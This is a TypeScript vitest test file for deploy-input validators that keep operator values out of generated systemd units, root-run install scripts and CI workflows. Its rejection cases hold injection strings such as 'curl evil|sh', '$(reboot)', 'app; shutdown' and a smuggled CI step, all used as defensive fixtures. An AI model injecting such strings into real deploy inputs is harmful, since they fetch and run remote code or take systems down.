/**
 * Deploy-input validation pins (hardening pass, 2026-11).
 *
 * Every generated artifact (systemd units, root-run install.sh, CI workflow,
 * compose, env templates) interpolates operator flags or repo-controlled
 * values — the validators reject injection vectors fail-fast. Mirrors the
 * Caddyfile contract in ops-proxy.ts.
 */
import { describe, expect, it } from "vitest";
import {
  sanitizeServiceName,
  validateAppDir,
  validateCiTarget,
  validateDeployDir,
  validateDeployInputs,
  validateDeployUser,
  validateDomain,
  validateHealthPath,
  validatePort,
  validateServiceName,
} from "../src/utils/validate-deploy.js";

describe("validateServiceName", () => {
  it("accepts unit-charset names", () => {
    expect(validateServiceName("my-app")).toBe("my-app");
    expect(validateServiceName("App1.v2_beta")).toBe("App1.v2_beta");
  });

  it("rejects path escapes and shell metacharacters", () => {
    expect(() => validateServiceName("/etc/systemd/system/pwned")).toThrow();
    expect(() => validateServiceName("../../escape")).toThrow();
    expect(() => validateServiceName('x"; curl evil|sh; #')).toThrow();
    expect(() => validateServiceName("@scope/api")).toThrow();
  });
});

describe("sanitizeServiceName", () => {
  it("reduces scoped npm names to unit charset", () => {
    expect(sanitizeServiceName("@acme/api")).toBe("acme_api");
    expect(sanitizeServiceName("my-app")).toBe("my-app");
    expect(sanitizeServiceName("/etc/systemd/system/pwned")).toBe("etc_systemd_system_pwned");
    expect(sanitizeServiceName("///")).toBe("");
  });
});

describe("validateDeployUser / validateHealthPath / validatePort / validateDomain", () => {
  it("user: POSIX shape only", () => {
    expect(validateDeployUser("www-data")).toBe("www-data");
    expect(() => validateDeployUser("app; shutdown")).toThrow();
    expect(() => validateDeployUser("0root")).toThrow();
  });

  it("healthPath: path charset, no shell-dangerous characters", () => {
    expect(validateHealthPath("/health/ready")).toBe("/health/ready");
    expect(() => validateHealthPath('/health"; curl evil; "')).toThrow();
    expect(() => validateHealthPath("$(reboot)")).toThrow();
    expect(() => validateHealthPath("health")).toThrow();
  });

  it("port: integer 1-65535 (fractional ports used to pass isFinite)", () => {
    expect(validatePort(3000)).toBe(3000);
    expect(() => validatePort(3000.5)).toThrow();
    expect(() => validatePort(0)).toThrow();
    expect(() => validatePort(70000)).toThrow();
    expect(() => validatePort(Number.NaN)).toThrow();
  });

  it("domain: hostname shape (newline injection rejected)", () => {
    expect(validateDomain("app.example.com")).toBe("app.example.com");
    expect(() => validateDomain("example.com\nEVIL=yes")).toThrow();
    expect(() => validateDomain("not a host")).toThrow();
  });
});

describe("validateCiTarget / validateDeployDir / validateAppDir", () => {
  it("CI target: user@host only", () => {
    expect(validateCiTarget("deploy@example.com")).toBe("deploy@example.com");
    expect(() => validateCiTarget("deploy@example.com\n- run: curl evil")).toThrow();
    expect(() => validateCiTarget("no-at-sign")).toThrow();
  });

  it("deploy dir: absolute or ~/ paths, no quotes or $", () => {
    expect(validateDeployDir("/srv/app")).toBe("/srv/app");
    expect(validateDeployDir("~/apps/app")).toBe("~/apps/app");
    expect(() => validateDeployDir('/srv "/> <- injected')).toThrow();
    expect(() => validateDeployDir("relative/path")).toThrow();
  });

  it("app dir: absolute, shell-safe", () => {
    expect(validateAppDir("/srv/app")).toBe("/srv/app");
    expect(() => validateAppDir("~/app")).toThrow(); // unit/deploy scripts want absolute
    expect(() => validateAppDir('/srv "$(reboot)"')).toThrow();
    // Generation may run on Windows: drive-letter absolutes are accepted and
    // normalized to forward slashes for the emitted Linux scripts.
    expect(validateAppDir("C:\\Users\\ops\\app")).toBe("C:/Users/ops/app");
    expect(validateAppDir("D:/srv/app")).toBe("D:/srv/app");
    // Windows runners hand out 8.3 short names — tildes are legal there.
    expect(validateAppDir("C:\\Users\\RUNNER~1\\AppData\\Local\\Temp\\app")).toBe(
      "C:/Users/RUNNER~1/AppData/Local/Temp/app",
    );
    expect(() => validateAppDir("C:relativepath")).toThrow(); // not absolute
  });
});

describe("validateDeployInputs", () => {
  it("validates every defined field", () => {
    expect(() =>
      validateDeployInputs({
        projectName: "ok-app",
        user: "app",
        appDir: "/srv/app",
        port: 3000,
        healthPath: "/health",
        domain: "app.example.com",
        deployHost: "deploy@example.com",
        deployDir: "/srv/app",
      }),
    ).not.toThrow();
    expect(() => validateDeployInputs({ projectName: 'x"; evil' })).toThrow();
    expect(() => validateDeployInputs({ port: 0 })).toThrow();
  });

  it("treats empty strings as unset (flag-less defaults)", () => {
    expect(() =>
      validateDeployInputs({ deployHost: "", deployDir: "", user: "", domain: "" }),
    ).not.toThrow();
  });
});
